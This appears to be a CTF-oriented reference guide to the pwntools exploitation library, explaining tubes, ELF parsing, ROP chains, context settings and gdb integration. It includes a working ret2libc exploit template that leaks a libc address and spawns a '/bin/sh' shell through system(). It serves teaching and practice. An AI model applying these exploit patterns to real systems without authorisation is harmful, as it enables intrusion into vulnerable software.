## pwntools Full API — tubes, ELF, ROP, context, gdb integration

### Conceptual Foundation

pwntools is a Python library that abstracts the repetitive plumbing of binary exploitation: byte-level I/O with a target process or socket, parsing binary metadata, automated gadget discovery, and controlled debugging. Understanding it well means understanding what each subsystem is modeling.

- **Tubes** model a bidirectional byte stream. A local process, a remote TCP connection, and an SSH channel are all fundamentally "send bytes, receive bytes" — pwntools unifies them under one interface (`pwn.tube`) so exploit logic is interchangeable between local testing and remote submission.
- **ELF** parsing models the on-disk binary format the OS loader consumes — sections, symbols, relocations, and (with PIE) the base-address-relative offsets that matter once you leak an address.
- **ROP** models the stack-pivoting technique of chaining short instruction sequences ending in `ret` to perform Turing-complete computation without injecting new executable code — necessary once NX prevents shellcode execution on the stack.
- **context** is global exploit-environment state (architecture, OS, log level, endianness) that every other subsystem reads implicitly, so you set it once instead of passing `arch='amd64'` to every function.
- **gdb integration** automates the annoying part of debugging a spawned child process — attaching a debugger to a process you just forked, at the right moment, with breakpoints pre-set.

---

### `context` — Global Exploit State

**What it is**

A singleton-like object holding architecture, bit-width, OS, endianness, and logging verbosity. Nearly every pwntools function (packing, ROP gadget search, shellcraft) reads `context` implicitly rather than taking explicit parameters.

```python
from pwn import *

context.arch = 'amd64'      # 'i386', 'amd64', 'arm', 'aarch64', 'mips'
context.os = 'linux'        # default; rarely changed
context.bits = 64           # usually inferred from arch
context.endian = 'little'   # 'big' for MIPS/SPARC targets
context.log_level = 'debug' # 'info' (default), 'debug', 'warning', 'error'
```

- `context.arch` affects `p64`/`p32` packing helpers (which byte order/width is "native"), `asm()`/`disasm()` target, and shellcraft template selection.
- `context.log_level = 'debug'` is the single most useful line during development — it dumps every byte sent/received in hexdump form, letting you visually diff expected vs actual protocol framing.
- `context.terminal` tells pwntools which terminal emulator to spawn for `gdb.attach()` (e.g., `context.terminal = ['tmux', 'splitw', '-h']`), since pwntools cannot guess your window manager.

**Why it matters for CTF recognition**: if `context` is wrong (e.g., you forgot to set `amd64` and pwntools defaults to `i386`), `p64()` will silently misbehave or the ROP chain will pack pointers at the wrong width. A garbled/short payload with no crash-time explanation is a common symptom of unset or mismatched context — check this first.

---

### Tubes — Unified I/O Abstraction

**Underlying concept**: a tube is any object supporting `send`, `recv`, `sendline`, `recvline`, `recvuntil`, `interactive()`. `process`, `remote`, and `ssh` all subclass `tube`, so exploit code written against one works against the others with a single line changed.

```python
p = process('./vuln')                    # local subprocess
r = remote('ctf.example.com', 1337)      # TCP socket
s = ssh(host='target', user='ctf', password='pw')
sh = s.process('./vuln')                 # remote process over SSH channel
```

**Core send/recv primitives**

| Function | Behavior |
| --- | --- |
| `send(data)` | Raw bytes, no newline appended |
| `sendline(data)` | Appends `context.newline` (default `\n`) |
| `recv(n)` | Reads up to `n` bytes, blocks until at least 1 arrives or timeout |
| `recvline()` | Reads until newline, inclusive |
| `recvuntil(delim)` | Reads until `delim` bytes appear — the workhorse for scraping leaked values out of program prompts |
| `recvn(n)` | Reads exactly `n` bytes, blocking |
| `recvall()` | Reads until EOF — useful for one-shot programs |
| `sendafter(delim, data)` | `recvuntil(delim)` then `send(data)` — collapses the extremely common "wait for prompt, then respond" pattern into one call |
| `interactive()` | Hands the tube to your terminal directly — used at the end of an exploit once a shell is spawned |

**Why `recvuntil` matters at a low level**: CTF binaries print prompts like `Enter your name:` . If you `send()` your payload before that prompt is fully flushed to the socket buffer, the payload lands in the wrong place relative to the program's `read()` call, or gets consumed by the wrong `scanf`/`fgets` invocation. `recvuntil` synchronizes your script's state machine with the target's actual execution state — this is the single most common source of "works locally, breaks remote" bugs, since local pipes buffer differently than TCP sockets.

**Worked pattern**

```python
p = process('./vuln')
p.recvuntil(b'Enter name: ')
p.sendline(b'A' * 40 + p64(0xdeadbeef))
p.recvuntil(b'Result: ')
leak = p.recvline().strip()
leaked_addr = int(leak, 16)
log.info(f"Leaked address: {hex(leaked_addr)}")
p.interactive()
```

---

### ELF — Binary Metadata Parsing

**Underlying concept**: ELF (Executable and Linkable Format) is the Linux binary layout — a header describing entry point and architecture, a section table (`.text`, `.data`, `.bss`, `.plt`, `.got`), and a symbol table mapping names to addresses. pwntools wraps `pyelftools` to expose this as a Python object.

```python
elf = ELF('./vuln')
elf.symbols['main']       # address of main() (static or PIE-relative)
elf.got['puts']           # Global Offset Table entry address for puts
elf.plt['puts']           # Procedure Linkage Table stub address
elf.bss()                 # address of writable .bss segment — good ROP chain scratch space
elf.checksec()            # prints Canary/NX/PIE/RELRO status, same as the standalone checksec tool
```

- `.got` vs `.plt`: the PLT is a stub that jumps through the GOT; the GOT entry is what the dynamic linker overwrites at runtime with the real libc address on first call (lazy binding) or at load time (if `BIND_NOW`/full RELRO). **GOT overwrite** exploits target `.got` entries directly because they're writable; leaking `.got` entries is how you defeat ASLR against libc when you have an arbitrary-read primitive.
- `elf.checksec()` output directly tells you which exploitation technique class applies: no canary → stack smashing with direct return-address overwrite; NX enabled → cannot execute shellcode on stack, must ROP; PIE enabled → need an infoleak before any absolute-address-dependent chain; partial RELRO → GOT overwrite is viable, full RELRO → it is not [Inference — full RELRO makes the GOT read-only after binding, but I have not verified specific pwntools output formatting against a live binary in this session].

**PIE-relative addressing pattern**

```python
elf = ELF('./vuln')
libc = ELF('./libc.so.6')

leak = ... # obtained via infoleak primitive
libc.address = leak - libc.symbols['puts']   # rebase libc using a known leaked symbol
system_addr = libc.symbols['system']
binsh_addr = next(libc.search(b'/bin/sh\x00'))
```

`libc.search(bytes)` scans the mapped ELF for a byte pattern and yields addresses — commonly used to find the `/bin/sh` string inside libc's rodata rather than needing to supply your own.

---

### ROP — Automated Gadget Chaining

**Underlying concept**: with NX enabled, the stack is non-executable, so injected shellcode won't run. Return-Oriented Programming instead overwrites the return address (and subsequent stack words) with addresses of short existing instruction sequences ("gadgets") already present in the binary or libc, each ending in `ret`. Each `ret` pops the next stack value into `$rip`, chaining gadget execution — effectively repurposing existing code as a weird instruction set.

```python
rop = ROP(elf)
rop.raw(elf.symbols['main'])          # push a raw value onto the chain
rop.call('puts', [elf.got['puts']])   # call puts(elf.got['puts']) — auto-selects a pop-rdi;ret gadget for arg1
print(rop.dump())                     # human-readable chain layout for debugging
payload = flat({
    40: rop.chain()
})
```

- `rop.call(func, args)` auto-searches loaded gadgets for the argument-setup instructions the calling convention requires (e.g., `pop rdi; ret` for the first argument on x86-64 System V ABI) and assembles them plus the call target into the chain automatically.
- `rop.chain()` returns the packed bytes ready to concatenate after your buffer-overflow padding.
- **Why gadgets exist reliably in any sufficiently large binary**: x86 instructions are variable-length and unaligned reads into the middle of an instruction stream decode as different, valid instructions than the compiler intended — this is why gadget-rich regions cluster densely in any binary over a few KB, especially libc.

**ret2libc worked pattern** (defeating NX without needing a ROP chain beyond a single call)

```python
elf = ELF('./vuln')
libc = ELF('./libc.so.6')
p = process('./vuln')

p.recvuntil(b'Enter input: ')
payload = b'A' * offset
payload += p64(pop_rdi_gadget)
payload += p64(elf.got['puts'])
payload += p64(elf.plt['puts'])
payload += p64(elf.symbols['main'])   # loop back to main for a second-stage input
p.sendline(payload)

leaked_puts = u64(p.recvline().strip().ljust(8, b'\x00'))
libc.address = leaked_puts - libc.symbols['puts']

p.recvuntil(b'Enter input: ')
payload2 = b'A' * offset
payload2 += p64(pop_rdi_gadget)
payload2 += p64(next(libc.search(b'/bin/sh\x00')))
payload2 += p64(libc.symbols['system'])
p.sendline(payload2)
p.interactive()
```

`u64(data)` and `p64(value)` are pwntools' pack/unpack helpers matching the width set by `context.arch`; `ljust(8, b'\x00')` pads a leak shorter than 8 bytes (common when a leaked address has trailing null bytes that `recvline` truncates at a newline that doesn't exist, or when the leak is naturally under 8 significant bytes).

---

### gdb Integration — Automated Debugging

**Underlying concept**: normally, attaching gdb to a running exploit target requires manually finding the PID and racing to attach before the vulnerable code executes. pwntools automates spawn-then-attach so you can set breakpoints before the process runs its first instruction.

```python
context.terminal = ['tmux', 'splitw', '-h']

p = gdb.debug('./vuln', gdbscript='''
break *main+50
continue
''')

p.recvuntil(b'>')
p.sendline(b'test input')
p.interactive()
```

- `gdb.debug()` spawns the binary under gdb directly, executing `gdbscript` before continuing — equivalent to `gdb -x script ./vuln`.
- `gdb.attach(p, gdbscript=...)` attaches to an already-running `process` tube instead of spawning fresh — useful when you need the process past some initial state (e.g., after it's already read a config file) before debugging.
- `context.terminal` must be set correctly for your window manager or `gdb.attach` will fail silently or error — this is a common early-setup snag [Unverified — exact failure mode depends on pwntools version and is not something I can confirm without testing in this session].

**Why this matters for CTF workflow**: gdb integration collapses the debug loop from "run exploit → note crash → manually re-attach gdb → re-run → set breakpoint → re-trigger" into a single script re-run, since breakpoints are declared as part of the exploit script itself and persist across iterations as you refine offsets.

---

### Recognizing Which Subsystem Applies

Diagram of the flow — (svg_diagram):

<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 900 460">
\<style\>
text { font-family: monospace; font-size: 13px; fill: #1a1a1a; }
.title { font-size: 16px; font-weight: bold; }
.box { fill: #eef2f7; stroke: #34495e; stroke-width: 1.5; }
.decision { fill: #fdf3d1; stroke: #b8860b; stroke-width: 1.5; }
.arrow { stroke: #34495e; stroke-width: 1.5; marker-end: url(#arrowhead); fill: none; }
\</style\>
<text x="20" y="25" class="title">pwntools Subsystem Selection (svg_diagram)</text>
<rect x="20" y="50" width="220" height="50" rx="6" class="box" />
<text x="35" y="80">Run checksec on binary</text>
<path d="M240,75 L300,75" class="arrow" />
<polygon points="290,180 400,180 350,240 240,240" class="decision" />
<text x="255" y="215">NX enabled?</text>
<path d="M320,180 L320,120 L240,110" class="arrow" />
<text x="345" y="140">no</text>
<rect x="20" y="90" width="220" height="40" class="box" />
<text x="35" y="115">Stack shellcode injection</text>
<path d="M320,240 L320,290" class="arrow" />
<text x="330" y="270">yes</text>
<polygon points="220,290 420,290 370,350 270,350" class="decision" />
<text x="255" y="325">PIE enabled?</text>
<path d="M270,350 L150,400" class="arrow" />
<text x="180" y="385">yes</text>
<rect x="20" y="400" width="260" height="40" class="box" />
<text x="35" y="425">Need infoleak (ELF.got, puts leak)</text>
<path d="M370,350 L500,400" class="arrow" />
<text x="450" y="385">no</text>
<rect x="380" y="400" width="230" height="40" class="box" />
<text x="395" y="425">Direct ROP with static addrs</text>
<path d="M420,320 L620,290" class="arrow" />
<rect x="620" y="260" width="250" height="60" class="box" />
<text x="635" y="285">ROP class: build chain</text>
<text x="635" y="303">via rop.call() / rop.raw()</text>
<path d="M745,320 L745,360" class="arrow" />
<rect x="620" y="360" width="250" height="50" class="box" />
<text x="635" y="390">gdb.debug() to verify chain</text>
</svg>

---

### Common Failure Patterns and Diagnosis

- **Payload arrives truncated remote-only**: usually a missing `recvuntil` synchronization point before `send` — network sockets don't guarantee the same buffering timing as local pipes.
- **ROP chain crashes at first gadget**: stack alignment. x86-64 SysV ABI requires 16-byte stack alignment before `call` instructions inside libc functions (e.g., `system`); an extra `ret` gadget (a no-op "ret slide") is often inserted before `system` to fix parity. [Inference — this is a well-documented ABI requirement, but the exact symptom presentation is binary-dependent and not something I can generalize without seeing the specific crash.]
- **`u64()` throws on leak parsing**: leaked address bytes are shorter than 8 and need `.ljust(8, b'\x00')` padding, or contain a null byte that truncated a `%s`-style leak early.
- **`context.terminal` errors on gdb calls**: terminal emulator not set or not matching what's actually installed/running in the session.

---

**Related Topics**

- Format string vulnerabilities and arbitrary read/write primitives
- Heap exploitation (tcache poisoning, fastbin dup, unsorted bin attacks) with pwntools heap helpers
- `shellcraft` and `asm()` for architecture-specific shellcode generation
- Automated exploitation with `pwnlib.rop.srop` (sigreturn-oriented programming)
- Writing exploit templates (`pwn template`) for rapid CTF scaffolding
- Multi-stage exploit chaining: partial overwrite techniques for ASLR bypass without a full leak